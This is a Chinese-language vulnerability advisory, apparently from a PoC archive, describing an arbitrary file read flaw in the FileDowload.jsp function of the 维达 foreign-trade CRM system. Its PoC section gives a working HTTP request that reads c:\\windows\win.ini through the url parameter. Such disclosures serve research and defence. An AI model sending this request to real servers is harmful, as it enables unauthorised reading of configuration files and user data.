---
title: 维达外贸客户关系管理系统FileDowload存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 维达外贸客户关系管理系统
published: '2025-11-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10305.html
biupoc_url: https://poc.biu.life/ti/rAKlFJ2swioQkXs2IrORIRRnHl_PET-OOJXpQzqdWHpbD5lDfEYBXHdMQAQAkrdqoH8_RAQ8GFzVH4sDPZ1G6C9g4_6y6erUQ5cZAPsmr1Z0pP3kgqW-0n8USgNV9-gEHN3rPCO97Hk
references:
- https://cn-sec.com/archives/4657406.html
- https://www.wlaqsys.com/archives/12613
- https://www.ddpoc.com/DVB-2025-10305.html
- https://cn-sec.com/archives/tag/%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://cn-sec.com/archives/tag/filedowload
---

# 维达外贸客户关系管理系统FileDowload存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rAKlFJ2swioQkXs2IrORIRRnHl_PET-OOJXpQzqdWHpbD5lDfEYBXHdMQAQAkrdqoH8_RAQ8GFzVH4sDPZ1G6C9g4_6y6erUQ5cZAPsmr1Z0pP3kgqW-0n8USgNV9-gEHN3rPCO97Hk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：维达外贸客户关系管理系统
- **收录日期**：2025-11-04
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统中的FileDowload功能存在任意文件读取漏洞，攻击者可以利用该漏洞通过构造特定的请求，读取服务器上任意文件的内容。这可能包括敏感的配置文件、用户数据或其他重要信息，进而导致数据泄露和系统安全风险。此漏洞的根本原因在于对用户输入缺乏充分的验证和限制，使得攻击者能够绕过访问控制。为保护系统安全，建议开发团队立即修复该漏洞，通过实施严格的路径验证、访问权限控制以及敏感文件的保护措施，防止未授权的文件访问。

## PoC

```http
GET /file/FileDowload.jsp?url=c:\\windows\win.ini HTTP/1.1
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统filedowload存在任意文件读取漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统filedowload存在任意文件读取漏洞.http)


## 参考链接

- https://cn-sec.com/archives/4657406.html
- https://www.wlaqsys.com/archives/12613
- https://www.ddpoc.com/DVB-2025-10305.html
- https://cn-sec.com/archives/tag/%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://cn-sec.com/archives/tag/filedowload
